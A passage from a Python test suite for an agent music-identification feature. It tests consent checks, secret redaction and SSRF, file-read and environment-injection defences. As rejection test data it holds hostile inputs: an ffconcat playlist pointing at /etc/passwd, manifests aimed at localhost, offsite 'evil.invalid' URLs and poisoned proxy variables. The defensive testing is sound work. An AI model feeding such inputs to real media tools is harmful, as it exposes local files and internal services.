            self.assertEqual(self.raw_path.read_bytes(), b'Existing raw source')

    def test_snapshot_preserves_metadata_and_body_for_all_newlines(self):
        original = self.card_path.read_bytes()
        for newline in (b'\n', b'\r\n', b'\r', b'mixed'):
            with self.subTest(newline=newline):
                encoded = (b''.join(line + (b'\r', b'\r\n', b'\n')[i % 3]
                                    for i, line in enumerate(original.split(b'\n')))
                           if newline == b'mixed' else original.replace(b'\n', newline))
                self.card_path.write_bytes(encoded)
                before_meta, before_body = yakala.read_card(self.card_path)
                def extract(_vault, card, *_args):
                    self.assertEqual((card['meta'], card['body']), (before_meta, before_body))
                    return 'Expected extracted text', 'test', None
                result = self.process(side_effect=extract)
                after, body = yakala.read_card(self.card_path)
                for field in ('tur', 'baslik', 'visibility', 'kaynak_turu'):
                    self.assertEqual(after[field], before_meta[field])
                self.assertEqual(after['visibility'], 'private')
                self.assertEqual(yakala.read_card(self.raw_path)[0]['visibility'], 'private')
                self.assertIn('Original source text', body)
                self.assertIn('Initial reason', body)
                self.assertEqual(result['kartlar'][0]['durum'], 'cikarildi')

SOURCE = 'https://www.youtube.com/shorts/abcdefghijk?tracking=remove-me'

MEDIA = 'https://r1.example.googlevideo.com/videoplayback?signature=source-only'

TOKEN = 'TEST_audd_secret_123456'

def fixture_wav(seconds=1):
    output = io.BytesIO()
    with wave.open(output, 'wb') as handle:
        handle.setnchannels(1)
        handle.setsampwidth(2)
        handle.setframerate(16000)
        handle.writeframes(struct.pack('<4h', 0, 10000, 0, -10000) * (4000 * seconds))
    return output.getvalue()

def atom(name, payload=b''):
    return struct.pack('>I4s', len(payload) + 8, name) + payload

class MusicFiles(AgentFiles):
    def new_job(self, extract=False, upload=False, network='acik', source=SOURCE, delivery=None):
        self.configure(ag=network)
        saved, _ = self.card(url=source)
        consent = {'schema': 1, 'extract': extract, 'upload': 'audd' if upload else None}
        sent = yakala.enqueue_agent(self.vault, self.state, saved['id'], 'Sarkiyi bul ve mesru baglanti ver',
                                    delivery_id=delivery, music=consent if extract or upload else None)
        job = yakala._agent_load_job(self.vault, self.state, sent['job_id'])
        return self.start_tools(job)

    def change_running_job(self, job, **changes):
        self.save_job(yakala._agent_load_job(self.vault, self.state, job['id']), **changes)

    def identify(self, job):
        return yakala._agent_music_tool(self.vault, self.state, job, 'music_identify')

    def token(self):
        source = Path(self.tmp.name).resolve() / 'audd-input.txt'
        source.write_text(TOKEN, encoding='utf-8')
        result = yakala.configure_agent_music(self.vault, self.state, 'audd', source)
        self.assertNotIn(TOKEN, json.dumps(result))
        return yakala._agent_music_credential_path(self.vault, self.state)

    def fake_flow(self, error=None):
        metadata = {'status': 'metadata', 'recognized': False, 'candidates': [], 'description': ''}
        provider = {'status': 'recognized', 'recognized': True, 'provider': 'audd',
                    'title': 'Fixture song', 'artist': 'Fixture artist', 'listening_links': []}
        patches = [mock.patch.object(yakala, '_agent_music_info', return_value=metadata),
                   mock.patch.object(yakala, '_agent_music_ytdlp', return_value={'url': MEDIA, 'protocol': 'https'}),
                   mock.patch.object(yakala, '_agent_music_http', return_value={'body': fixture_wav(),
                                                                               'content_type': 'audio/wav'}),
                   mock.patch.object(yakala, '_agent_music_sample', return_value=fixture_wav()),
                   mock.patch.object(yakala, '_agent_music_audd', return_value=provider, side_effect=error)]
        return [self.enterContext(item) for item in patches]

    def approved_flow(self, **options):
        self.token()
        job = self.new_job(extract=True, upload=True)
        _, *steps = self.fake_flow(**options)
        return job, *steps

    def identify_without_extraction(self, job):
        with mock.patch.object(yakala, '_agent_music_info', return_value={}), \
                mock.patch.object(yakala, '_agent_music_ytdlp') as external:
            result = self.tool(job, 'music_identify')
        external.assert_not_called()
        return result

class MusicConsentTest(MusicFiles):
    def test_neither_the_request_nor_an_open_network_grants_upload_or_extraction(self):
        for network in ('kisitli', 'acik'):
            with self.subTest(network=network):
                job = self.new_job(network=network, source='https://youtu.be/' + network[0] * 11)
                self.assertNotIn('music', job)
                self.assertEqual(yakala._agent_music_permissions(job), {'schema': 1, 'extract': False, 'upload': None})
                result = self.identify_without_extraction(job)
                self.assertEqual(result['status'], 'approval_required')
                self.assertIn('--ses-isle', result['next_cli'])

    def test_invalid_consent_without_enqueue(self):
        self.configure(ag='acik')
        saved, _ = self.card(url=SOURCE)
        with self.subTest('upload_without_extract'), self.assertRaises(ValueError):
            yakala.enqueue_agent(self.vault, self.state, saved['id'], 'Sarkiyi bul',
                                  music={'schema': 1, 'extract': False, 'upload': 'audd'})
        with self.subTest('extract_on_restricted'), self.assertRaises(ValueError):
            self.new_job(extract=True, network='kisitli')
        self.assertEqual(yakala._agent_jobs(self.vault, self.state), [])
        self.spawned.assert_not_called()

    def test_model_cannot_supply_any_url_path_command_token_or_permission(self):
        job = self.new_job()
        with mock.patch.object(yakala, '_agent_music_tool') as external:
            for name in ('music_info', 'music_identify'):
                for key in ('url', 'path', 'command', 'token', 'upload', 'consent', 'extract'):
                    with self.subTest(name=name, key=key), self.assertRaises(ValueError):
                        self.tool(job, name, **{key: True})
        external.assert_not_called()

    def test_cli_permissions_are_durable_before_spawn(self):
        self.configure(ag='acik')
        saved, _ = self.card(url=SOURCE)
        captured = []
        self.spawned.side_effect = lambda *_: captured.append(yakala._agent_jobs(self.vault, self.state))
        with mock.patch.object(sys, 'stdout', io.StringIO()):
            self.assertEqual(yakala.main(['ajan-gonder', saved['id'], '--istek', 'Sarkiyi tani', '--ses-isle',
                                          '--tani-servise-gonder'], vault=self.vault, state=self.state), 0)
        self.assertEqual(captured[0][0]['music'], {'schema': 1, 'extract': True, 'upload': 'audd'})
        self.assertEqual(captured[0][0]['state'], 'queued')

    def test_delivery_retry_cannot_elevate_existing_consent(self):
        job = self.new_job(delivery='1' * 32)
        with self.assertRaises(ValueError):
            yakala.enqueue_agent(self.vault, self.state, job['card_id'], job['request'], delivery_id='1' * 32,
                                  music={'schema': 1, 'extract': True, 'upload': 'audd'})
        self.assertNotIn('music', yakala._agent_load_job(self.vault, self.state, job['id']))

    def test_tampered_non_boolean_consent_is_rejected_on_load(self):
        job = self.new_job()
        for permissions in ({'schema': 1, 'extract': 1, 'upload': None},
                            {'schema': 1, 'extract': True, 'upload': 'custom-service'},
                            {'schema': 1, 'extract': True, 'upload': 'audd', 'url': MEDIA}):
            self.save_job(job, music=permissions)
            with self.subTest(permissions=permissions), self.assertRaises(ValueError):
                yakala._agent_load_job(self.vault, self.state, job['id'])

    def test_complete_closes_new_music_tools(self):
        job = self.new_job()
        (self.job_dir(job) / 'result.json').write_text('{}', encoding='utf-8')
        for name in ('music_info', 'music_identify'):
            self.assertRaises(ValueError, self.tool, job, name)

class MusicMetadataTest(MusicFiles):
    def test_source_canonicalization_and_apple_query(self):
        cases = [
            (SOURCE, ('youtube', 'https://www.youtube.com/watch?v=abcdefghijk')),
            ('https://www.instagram.com/reel/ABC123/?igsh=personal', ('instagram', 'https://www.instagram.com/reel/ABC123/')),
            ('https://www.tiktok.com/@user/video/123456789/?token=secret', ('tiktok', 'https://www.tiktok.com/@user/video/123456789')),
        ]
        for url, expected in cases:
            self.assertEqual(yakala._agent_music_source(url), expected)
        for url, expected in (
            ('https://music.apple.com/us/album/example/123?i=456&uo=4', 'https://music.apple.com/us/album/example/123?i=456'),
            ('https://music.apple.com/us/album/example/123?i=private-text', 'https://music.apple.com/us/album/example/123'),
        ):
            self.assertEqual(yakala._agent_music_listening_link(url), expected)

    def test_unsupported_playlist_search_embedded_credentials_and_wrong_ports_rejected(self):
        for url in ('https://youtube.com/playlist?list=AAA', 'https://youtube.com/results?search_query=secret',
                    'https://youtube.com/watch?v=abcdefghijk&v=second', 'https://youtu.be/bad',
                    'https://user:pass@youtube.com/watch?v=abcdefghijk', 'http://youtu.be/abcdefghijk',
                    'https://youtube.com:444/watch?v=abcdefghijk', 'https://youtube.com.evil.invalid/watch?v=abcdefghijk'):
            with self.subTest(url=url), self.assertRaises(ValueError):
                yakala._agent_music_source(url)

    def test_tiktok_music_metadata_and_original_audio_are_separate_hints(self):
        data = {'itemInfo': {'itemStruct': {'music': {'title': 'Orijinal ses', 'authorName': 'Fixture user',
                                                    'original': True}}}}
        body = ('<html><meta property="og:title" content="Video">'
                '<script type="application/json">' + json.dumps(data) + '</script></html>').encode()
        result = yakala._agent_music_metadata(body, 'text/html', SOURCE)
        self.assertFalse(result['recognized'])
        self.assertTrue(result['candidates'][0]['original_audio'])
        self.assertEqual(result['candidates'][0]['verification'], 'source_metadata_only')

    def test_jsonld_instagram_and_youtube_metadata_fields(self):
        for body, ctype, key, value in (
            (json.dumps({'music_info': {'music_asset_info': {'title': 'Fixture song', 'display_artist': 'Fixture artist'}}}).encode(),
             'application/json', 'artist', 'Fixture artist'),
            (json.dumps({'@type': 'MusicRecording', 'name': 'Second', 'byArtist': {'name': 'Another'}}).encode(),
             'application/json', 'title', 'Second'),
        ):
            self.assertEqual(yakala._agent_music_metadata(body, ctype, SOURCE)['candidates'][0][key], value)
        yt = b'<html><script>var ytInitialPlayerResponse = {"videoDetails":{"shortDescription":"Music: Test"}};</script></html>'
        result = yakala._agent_music_metadata(yt, 'text/html', SOURCE)
        self.assertEqual((result['description'], result['recognized']), ('Music: Test', False))

    def test_metadata_requests_only_original_url_once_and_never_grants_download_capability(self):
        job = self.new_job(network='kisitli')
        page = {'body': b'<html><meta property="og:title" content="Fixture"></html>', 'url': SOURCE,
                'content_type': 'text/html'}
        with mock.patch.object(yakala, '_agent_music_http', return_value=page) as fetched:
            first, again = self.tool(job, 'music_info'), self.tool(job, 'music_info')
        self.assertEqual(first['title'], 'Fixture')
        self.assertTrue(again['cached'])
        self.assertEqual(fetched.call_args.args, (SOURCE,))
        self.assertEqual(fetched.call_count, 1)
        self.assertFalse((self.job_dir(job) / 'source-urls.json').exists())

    def test_crashed_metadata_attempt_is_not_repeated(self):
        job = self.new_job()
        yakala._agent_create_json(self.job_dir(job) / 'music-info-attempt.json', {'schema': 1, 'attempted': True})
        with mock.patch.object(yakala, '_agent_music_http') as fetched:
            result = yakala._agent_music_tool(self.vault, self.state, job, 'music_info')
        self.assertEqual(result['status'], 'unavailable')
        fetched.assert_not_called()

class MusicCredentialsTest(MusicFiles):
    def test_service_is_disabled_until_user_configures_key(self):
        result = yakala.configure_agent_music(self.vault, self.state)
        self.assertIsNone(result['provider'])
        self.assertFalse(self.state.exists())

    def test_key_roundtrip_outside_vault_never_enters_config_job_prompt(self):
        keypath = self.token()
        job = self.new_job(extract=True, upload=True)
        self.assertEqual(yakala._agent_music_key(self.vault, self.state), TOKEN)
        self.assertFalse(keypath.resolve().is_relative_to(self.vault))
        self.assertNotIn(TOKEN, json.dumps(job))
        self.assertNotIn(TOKEN, yakala._agent_prompt(self.vault, job))
        self.assertNotIn(TOKEN, self.config_path.read_text(encoding='utf-8'))
        if os.name != 'nt':
            self.assertEqual(keypath.stat().st_mode & 0o777, 0o600)

    def test_key_off_switch_removes_service_without_touching_job_consent(self):
        keypath = self.token()
        job = self.new_job(extract=True, upload=True)
        yakala.configure_agent_music(self.vault, self.state, 'kapali')
        self.assertFalse(keypath.exists())
        self.assertEqual(yakala._agent_music_permissions(job)['upload'], 'audd')
        self.assertIsNone(yakala._agent_music_key(self.vault, self.state))

    def test_vault_internal_state_or_input_key_is_rejected(self):
        for state in (self.vault, self.vault / '.private-state'):
            self.assertRaises(ValueError, yakala.configure_agent_music, self.vault, state)
        inputpath = self.vault / 'secret.txt'
        inputpath.write_text(TOKEN, encoding='utf-8')
        self.assertRaises(ValueError, yakala.configure_agent_music, self.vault, self.state, 'audd', inputpath)

    @unittest.skipIf(os.name == 'nt', 'POSIX permission mode; Windows DPAPI checked separately')
    def test_world_readable_key_is_rejected(self):
        keypath = self.token()
        keypath.chmod(0o644)
        self.assertRaises(ValueError, yakala._agent_music_key, self.vault, self.state)

    @unittest.skipUnless(os.name == 'nt', 'Requires actual Windows CurrentUser DPAPI')
    def test_windows_dpapi_ciphertext_and_roundtrip(self):
        raw = TOKEN.encode()
        encrypted = yakala._agent_music_dpapi(raw, True)
        self.assertNotIn(raw, encrypted)
        self.assertEqual(yakala._agent_music_dpapi(encrypted, False), raw)

    def test_ambient_credentials_proxy_and_code_environment_do_not_reach_tools(self):
        environment = {'AUDD_API_TOKEN': TOKEN, 'BEYIN_AUDD_TOKEN': TOKEN, 'HTTP_PROXY': 'http://bad/',
                       'HTTPS_PROXY': 'http://bad/', 'ALL_PROXY': 'http://bad/', 'NO_PROXY': '*',
                       'PYTHONPATH': str(self.vault), 'SSL_CERT_FILE': str(self.vault / 'evil.pem')}
        with mock.patch.dict(os.environ, environment):
            child = yakala._agent_music_process_env()
            agent = yakala._agent_env(self.state)
        for name in environment:
            self.assertNotIn(name, child)
        self.assertNotIn('AUDD_API_TOKEN', agent)
        self.assertNotIn('BEYIN_AUDD_TOKEN', agent)

    def test_noninteractive_key_entry_without_file_is_rejected(self):
        with mock.patch.object(sys, 'stdin', mock.Mock(isatty=lambda: False)), mock.patch('getpass.getpass') as secret:
            self.assertRaises(ValueError, yakala.configure_agent_music, self.vault, self.state, 'audd')
        secret.assert_not_called()

    def test_token_error_echo_and_untrusted_links_are_not_returned(self):
        result = yakala._agent_music_audd_result({'status': 'error', 'error': {'message': TOKEN}}, TOKEN)
        self.assertNotIn(TOKEN, json.dumps(result))
        self.assertFalse(result['recognized'])
        found = {'title': 'Fixture', 'artist': 'Artist', 'album': TOKEN,
                 'song_link': 'https://lis.tn/123?token=' + TOKEN,
                 'spotify': {'external_urls': {'spotify': 'https://evil.invalid/listen'}},
                 'apple_music': {'url': 'https://music.apple.com/tr/album/123?tracking=x#fragment'}}
        result = yakala._agent_music_audd_result({'status': 'success', 'result': found}, TOKEN)
        self.assertNotIn(TOKEN, json.dumps(result))
        self.assertEqual(result['listening_links'], ['https://music.apple.com/tr/album/123'])
        self.assertIsNone(result['confidence'])

    def test_raw_secret_is_removed_before_string_truncation(self):
        for token in (TOKEN, 'x' * 400):
            response = {'status': 'success', 'result': {'title': 'prefix' * 48 + token, 'artist': 'Artist'}}
            with self.subTest(length=len(token)), self.assertRaises(ValueError):
                yakala._agent_music_audd_result(response, token)

class MusicReplayAndServiceTest(MusicFiles):
    def test_expired_worker_lease_during_extraction_stops_before_media_request(self):
        job, extract, download, local, service = self.approved_flow()
        def expire(*_args):
            self.change_running_job(job, runtime_deadline_ns=0)
            return {'url': MEDIA, 'protocol': 'https'}
        extract.side_effect = expire
        self.assertEqual(self.identify(job)['status'], 'unavailable')
        for call in (download, local, service):
            call.assert_not_called()

    def test_dead_worker_after_sampling_cannot_start_a_provider_post(self):
        job, _, _, local, service = self.approved_flow()
        def lose_worker(*_args):
            self.change_running_job(job, worker_identity=dict(job['worker_identity'], birth='different-worker'))
            return fixture_wav()
        local.side_effect = lose_worker
        self.assertEqual(self.identify(job)['status'], 'unavailable')
        service.assert_not_called()
        self.assertFalse((self.job_dir(job) / 'music-provider-attempt.json').exists())

    def test_worker_lease_is_checked_after_durable_provider_marker(self):
        job, *_, service = self.approved_flow()
        original_create = yakala._agent_create_json
        def expire_after_marker(path, value):
            original_create(path, value)
            if Path(path).name == 'music-provider-attempt.json':
                self.change_running_job(job, runtime_deadline_ns=0)
        with mock.patch.object(yakala, '_agent_create_json', side_effect=expire_after_marker):
            self.assertEqual(self.identify(job)['status'], 'unavailable')
        service.assert_not_called()
        self.assertTrue((self.job_dir(job) / 'music-provider-attempt.json').exists())

    def test_missing_service_performs_no_extract_download_or_upload(self):
        result = self.identify_without_extraction(self.new_job(extract=True, upload=True))
        self.assertEqual(result['status'], 'unavailable')
        self.assertIn('anahtar yok', result['message'])

    def test_extraction_without_upload_consent_never_sends_sample(self):
        self.token()
        job = self.new_job(extract=True)
        *_, local, service = self.fake_flow()
        result = self.identify(job)
        self.assertEqual(result['status'], 'approval_required')
        local.assert_called_once()
        service.assert_not_called()
        self.assertNotIn('path', result)

    def test_provider_attempt_is_durable_before_request_and_cached_after(self):
        job, extract, download, local, service = self.approved_flow()
        folder = self.job_dir(job)
        def complete(sample, token, deadline):
            self.assertTrue((folder / 'music-provider-attempt.json').exists())
            self.assertEqual(token, TOKEN)
            return {'status': 'recognized', 'recognized': True, 'provider': 'audd'}
        service.side_effect = complete
        first, again = self.identify(job), self.identify(job)
        self.assertTrue(first['recognized'])
        self.assertTrue(again['cached'])
        for call in (extract, download, local, service):
            self.assertEqual(call.call_count, 1)
        self.assertFalse((folder / 'downloads').exists())
        self.assertFalse(any(path.suffix in ('.mp3', '.mp4', '.wav') for path in folder.iterdir()))
        for path in folder.glob('*.json'):
            self.assertNotIn(TOKEN, path.read_text(encoding='utf-8'))

    def test_provider_timeout_or_missing_result_after_crash_is_never_resent(self):
        job, *_, service = self.approved_flow(error=TimeoutError('arbitrary credential ' + TOKEN))
        result = self.identify(job)
        self.assertEqual(result['status'], 'unavailable')
        self.assertNotIn(TOKEN, json.dumps(result))
        (self.job_dir(job) / 'music-result.json').unlink()  # interrupted between charged request and durable result
        self.assertEqual((self.identify(job)['status'], service.call_count), ('unavailable', 1))

    def test_service_disabled_during_extraction_prevents_new_upload(self):
        job, extract, *_, service = self.approved_flow()
        def disable(*_args):
            yakala.configure_agent_music(self.vault, self.state, 'kapali')
            return {'url': MEDIA, 'protocol': 'https'}
        extract.side_effect = disable
        self.assertEqual(self.identify(job)['status'], 'unavailable')
        service.assert_not_called()
        self.assertFalse((self.job_dir(job) / 'music-provider-attempt.json').exists())

    def test_disable_cannot_return_between_final_authorization_and_post(self):
        job, *_, service = self.approved_flow()
        at_marker, release = threading.Event(), threading.Event()
        create = yakala._agent_create_json
        order = []
        def pause(path, value):
            if Path(path).name == 'music-provider-attempt.json':
                at_marker.set()
                self.assertTrue(release.wait(15))
            return create(path, value)
        def disable():
            yakala.configure_agent_music(self.vault, self.state, 'kapali')
            order.append('off')
        service.side_effect = lambda *_: order.append('post') or dict(status='unmatched', recognized=False, provider='audd')
        with mock.patch.object(yakala, '_agent_create_json', pause), ThreadPoolExecutor(2) as pool:
            sender = pool.submit(self.identify, job)
            self.assertTrue(at_marker.wait(10))
            off = pool.submit(disable)
            try:
                self.assertRaises(TimeoutError, off.result, 0.05)
            finally:
                release.set()
            sender.result(15)
            off.result(15)
        self.assertEqual(order, ['post', 'off'])
        self.assertIsNone(yakala._agent_music_key(self.vault, self.state))

    def test_no_match_is_not_reported_as_song_identified(self):
        result = yakala._agent_music_audd_result({'status': 'success', 'result': None}, TOKEN)
        self.assertEqual(result['status'], 'unmatched')
        self.assertFalse(result['recognized'])
        self.assertNotIn('title', result)

    def test_audd_posts_only_fixed_filename_audio_and_token_not_private_text_or_source_url(self):
        with mock.patch.object(yakala, '_agent_music_http', return_value={'body': b'{"status":"success","result":null}'}) as send:
            result = yakala._agent_music_audd(fixture_wav(), TOKEN, time.monotonic() + 5)
        self.assertEqual(result['status'], 'unmatched')
        self.assertEqual(send.call_args.args, ('https://api.audd.io/',))
        body = send.call_args.kwargs['body']
        self.assertIn(b'filename="sample.wav"', body)
        self.assertIn(TOKEN.encode(), body)
        self.assertNotIn(SOURCE.encode(), body)
        self.assertNotIn(str(self.vault).encode(), body)
        self.assertNotIn(b'name="url"', body)

class MusicMediaBoundaryTest(MusicFiles):
    def test_format_selection_ignores_manifest_drm_live_and_offsite_media(self):
        good = {'url': MEDIA, 'protocol': 'https', 'vcodec': 'none', 'acodec': 'aac', 'filesize': 3000}
        info = {'formats': [dict(good, url='https://evil.invalid/audio.mp4', filesize=1),
                            dict(good, protocol='m3u8_native', filesize=2),
                            dict(good, fragments=[{'url': 'private'}], filesize=3),
                            dict(good, has_drm=True, filesize=4), good]}
        self.assertEqual(yakala._agent_music_media_url(info, 'youtube'), MEDIA)
        for invalid in (dict(info, is_live=True), dict(info, has_drm=True),
                        {'url': 'https://r1.googlevideo.com/list.m3u8', 'protocol': 'https'},
                        {'formats': [dict(good, filesize=yakala._AGENT_MUSIC_SOURCE_BYTES + 1)]}):
            with self.subTest(invalid=invalid), self.assertRaises(ValueError):
                yakala._agent_music_media_url(invalid, 'youtube')

    def test_playlists_and_html_cannot_be_disguised_by_file_extension(self):
        for data in (b'#EXTM3U\nhttps://localhost/private', b'ffconcat version 1.0\nfile /etc/passwd',
                     b'<MPD><BaseURL>http://127.0.0.1</BaseURL></MPD>', b'<html>audio.mp3</html>'):
            self.assertRaises(ValueError, yakala._agent_music_demuxer, data)

    def test_sample_argv_accepts_only_pipe_protocol_and_magic_selected_demuxer(self):
        job = self.new_job()
        with mock.patch.object(yakala, '_agent_music_executable', return_value='/trusted/ffmpeg'), mock.patch.object(
                yakala, '_agent_music_run', return_value=b'\0' * 32000) as run:
            output = yakala._agent_music_sample(self.vault, self.state, job, fixture_wav(), time.monotonic() + 5)
        argv = run.call_args.args[0]
        self.assertEqual(argv[argv.index('-protocol_whitelist') + 1], 'pipe')
        self.assertEqual(argv[argv.index('-format_whitelist') + 1], 'wav')
        self.assertEqual((argv[argv.index('-i') + 1], argv[-1]), ('pipe:0', 'pipe:1'))
        self.assertEqual(run.call_args.kwargs['input_bytes'], fixture_wav())
        with wave.open(io.BytesIO(output), 'rb') as decoded:
            self.assertEqual((decoded.getnchannels(), decoded.getframerate()), (1, 16000))

    @unittest.skipUnless(shutil.which('ffmpeg'), 'Optional ffmpeg absent; fixture cannot run')
    def test_real_ffmpeg_truncates_synthetic_thirteen_second_wav_to_twelve_seconds(self):
        job = self.new_job()
        output = yakala._agent_music_sample(self.vault, self.state, job, fixture_wav(13), time.monotonic() + 5)
        self.assertEqual(len(output), 384044)
        with wave.open(io.BytesIO(output), 'rb') as decoded:
            self.assertEqual((decoded.getnframes(), decoded.getsampwidth()), (192000, 2))
            self.assertEqual(decoded.getnchannels(), 1)

    def test_mp4_relocation_validates_all_container_and_offset_bounds(self):
        ftyp, mdat = atom(b'ftyp', b'isom\0\0\0\0'), atom(b'mdat', b'fixture audio data')
        original_offset = len(ftyp) + 8
        for wide in (False, True):
            tag, code = (b'co64', '>Q') if wide else (b'stco', '>I')
            table = atom(tag, struct.pack('>II', 0, 1) + struct.pack(code, original_offset))
            moov = atom(b'moov', atom(b'trak', atom(b'mdia', atom(b'minf', atom(b'stbl', table)))))
            data = ftyp + mdat + moov
            fixed = yakala._agent_music_streamable_mp4(data)
            self.assertLess(fixed.index(b'moov'), fixed.index(b'mdat'))
            moved_offset = struct.unpack_from(code, fixed, fixed.index(tag) + 12)[0]
            self.assertEqual(moved_offset, original_offset + len(moov))
            self.assertEqual(fixed[moved_offset:moved_offset + len(b'fixture audio data')], b'fixture audio data')
            for bad in (data[:-1], ftyp + mdat + moov + moov,
                        ftyp + mdat + atom(b'moof') + moov,
                        ftyp + mdat + mdat + moov,
                        ftyp + mdat + b'\0\0\0\0' + moov[4:]):
                with self.subTest(wide=wide, bad=bad[-20:]), self.assertRaises(ValueError):
                    yakala._agent_music_streamable_mp4(bad)
            invalid = atom(tag, struct.pack('>II', 0, 1) + struct.pack(code, (1 << (64 if wide else 32)) - 1))
            with self.assertRaises(ValueError):
                yakala._agent_music_streamable_mp4(ftyp + mdat + atom(b'moov', atom(b'stbl', invalid)))

    def test_mp4_relocation_rejects_excessive_entries_deep_and_fragmented_boxes(self):
        ftyp, mdat = atom(b'ftyp', b'isom\0\0\0\0'), atom(b'mdat', b'fixture audio data')
        for forbidden in (b'cmov', b'mvex', b'iloc', b'saio', b'saiz'):
            with self.subTest(forbidden=forbidden), self.assertRaises(ValueError):
                yakala._agent_music_streamable_mp4(ftyp + mdat + atom(b'moov', atom(forbidden)))
        excess = atom(b'stco', struct.pack('>II', 0, 250001))
        with self.assertRaises(ValueError):
            yakala._agent_music_streamable_mp4(ftyp + mdat + atom(b'moov', atom(b'stbl', excess)))
        deep = atom(b'stbl')
        for _ in range(15):
            deep = atom(b'trak', deep)
        self.assertRaises(ValueError, yakala._agent_music_streamable_mp4, ftyp + mdat + atom(b'moov', deep))

    def test_executable_cannot_come_from_vault_or_shell_launcher(self):
        for path in (self.vault / 'yt-dlp.exe', Path(self.tmp.name) / 'yt-dlp.cmd'):
            path.write_text('not executable', encoding='utf-8')
            with mock.patch.object(shutil, 'which', return_value=str(path)), self.assertRaises(ValueError):
                yakala._agent_music_executable('yt-dlp', self.vault, self.state)

    def test_executable_ignores_relative_path_and_cwd_vault_decoy(self):
        exe_name = 'yt-dlp.exe' if os.name == 'nt' else 'yt-dlp'
        outside = Path(self.tmp.name) / 'outside-cwd'
        relbin = outside / 'relbin'
        absbin = Path(self.tmp.name) / 'trusted-bin'
        for folder in (self.vault, relbin, absbin):
            folder.mkdir(parents=True, exist_ok=True)
            tool = folder / exe_name
            tool.write_text('stub', encoding='utf-8')
            if os.name != 'nt':
                tool.chmod(0o755)
        here = os.getcwd()
        self.addCleanup(os.chdir, here)
        os.chdir(outside)
        with mock.patch.dict(os.environ, {'PATH': 'relbin'}), self.assertRaises(FileNotFoundError):
            yakala._agent_music_executable('yt-dlp', self.vault, self.state)
        os.chdir(self.vault)
        rel_only = os.pathsep.join(['', '.', os.path.relpath(relbin, self.vault)])
        with mock.patch.dict(os.environ, {'PATH': rel_only}), self.assertRaises(FileNotFoundError):
            yakala._agent_music_executable('yt-dlp', self.vault, self.state)
        mixed = os.pathsep.join(['', '.', os.path.relpath(relbin, self.vault), str(absbin)])
        with mock.patch.dict(os.environ, {'PATH': mixed}):
            resolved = yakala._agent_music_executable('yt-dlp', self.vault, self.state)
        self.assertEqual(Path(resolved).resolve(), (absbin / exe_name).resolve())

    def test_extractor_argv_disables_plugins_commands_javascript_and_remote_components(self):
        job = self.new_job()
        gateway = mock.MagicMock()
        gateway.__enter__.return_value.url = 'http://127.0.0.1:1234'
        with mock.patch.object(yakala, '_agent_music_executable', return_value='/trusted/yt-dlp'), mock.patch.object(
                yakala, '_AgentMusicProxy', return_value=gateway), mock.patch.object(yakala, '_agent_music_run',
                return_value=b'{"id":"abcdefghijk"}') as run:
            yakala._agent_music_ytdlp(self.vault, self.state, job, 'youtube',
                                     'https://www.youtube.com/watch?v=abcdefghijk', time.monotonic() + 30)
        argv = run.call_args.args[0]
        for flag in ('--ignore-config', '--no-plugin-dirs', '--no-js-runtimes', '--no-remote-components',
                     '--no-exec', '--no-cookies', '--no-cookies-from-browser', '--no-cache-dir', '--simulate'):
            self.assertIn(flag, argv)
        self.assertEqual(argv[-2:], ['--', 'https://www.youtube.com/watch?v=abcdefghijk'])
        self.assertEqual(argv[argv.index('--use-extractors') + 1], 'Youtube')

    def test_real_subprocess_stdout_flood_is_bounded_and_killed(self):
        command = [sys.executable, '-I', '-c', 'import os; os.write(1, b"x" * 1048576)']
        # Windows can hold the working folder of a killed process for a moment.
        with tempfile.TemporaryDirectory(ignore_cleanup_errors=True) as folder:
            self.assertRaises((ValueError, TimeoutError), yakala._agent_music_run, command, Path(folder), 3, 1024)

class MusicNetworkBoundaryTest(unittest.TestCase):
    def test_slow_http_headers_are_cut_off_at_absolute_deadline(self):
        def headers(client, stop):
            drip(client, stop, b'HTTP/1.1 200 OK\r\nX-Pad: ')

        port = loopback(self, headers)
        with socket.create_connection(('127.0.0.1', port)) as client, \
                mock.patch.object(yakala, '_agent_music_connect', return_value=client):
            started = time.monotonic()
            with self.assertRaises((OSError, ValueError)):
                yakala._agent_music_http('https://youtube.com/watch?v=abcdefghijk', platform='youtube',
                                         deadline=started + 0.25, limit=1024)
            self.assertLess(time.monotonic() - started, 2)

    def test_allowlist_matches_dns_suffix_boundaries_and_https_only(self):
        self.assertEqual(yakala._agent_music_allowed_url(MEDIA, 'youtube').hostname, 'r1.example.googlevideo.com')
        for url in ('https://evilgooglevideo.com/a', 'https://googlevideo.com.evil.invalid/a',
                    'http://googlevideo.com/a', 'https://u:p@googlevideo.com/a',
                    'https://googlevideo.com:444/a', 'https://127.0.0.1/a'):
            with self.subTest(url=url), self.assertRaises(ValueError):
                yakala._agent_music_allowed_url(url, 'youtube')

    def test_pinned_connection_never_resolves_host_a_second_time(self):
        answers = [(socket.AF_INET, socket.SOCK_STREAM, 6, '', ('8.8.8.8', 443))]
        channel = mock.Mock()
        with mock.patch.object(socket, 'getaddrinfo', return_value=answers) as dns, mock.patch.object(socket, 'socket', return_value=channel):
            result = yakala._agent_music_connect('https://youtube.com/', time.monotonic() + 5, tls=False)
        self.assertIs(result, channel)
        self.assertEqual(dns.call_count, 1)
        channel.connect.assert_called_once_with(('8.8.8.8', 443))

    def test_proxy_refuses_ip_userinfo_nonstandard_port_and_offsite_authorities(self):
        gateway = yakala._AgentMusicProxy('youtube', time.monotonic() + 5)
        for authority in ('127.0.0.1:443', '[::1]:443', 'youtube.com:80', 'youtube.com:444',
                          'username@youtube.com:443', 'evil.invalid:443', 'youtube.com.evil.invalid:443'):
            with self.subTest(authority=authority), self.assertRaises(ValueError):
                gateway.target(authority)

    def test_proxy_budget_cannot_be_reset_by_new_connections(self):
        gateway = yakala._AgentMusicProxy('youtube', time.monotonic() + 5)
        for _ in range(yakala._AGENT_MUSIC_PROXY_REQUESTS):
            gateway.consume(request=True)
        self.assertRaises(ValueError, gateway.consume, request=True)
        another = yakala._AgentMusicProxy('youtube', time.monotonic() + 5)
        another.consume(yakala._AGENT_MUSIC_PROXY_BYTES)
        self.assertRaises(ValueError, another.consume, 1)

    def test_http_redirect_to_private_offsite_or_downgrade_is_rejected_without_followup(self):
        for location in ('https://127.0.0.1/private', 'http://youtube.com/watch', 'https://evil.invalid/track'):
            response = mock.Mock(status=302)
            response.getheader.side_effect = lambda key, default=None: location if key == 'Location' else default
            connection = mock.Mock()
            connection.getresponse.return_value = response
            with mock.patch('http.client.HTTPConnection', return_value=connection), mock.patch.object(
                    yakala, '_agent_music_connect', return_value=mock.Mock()) as connect:
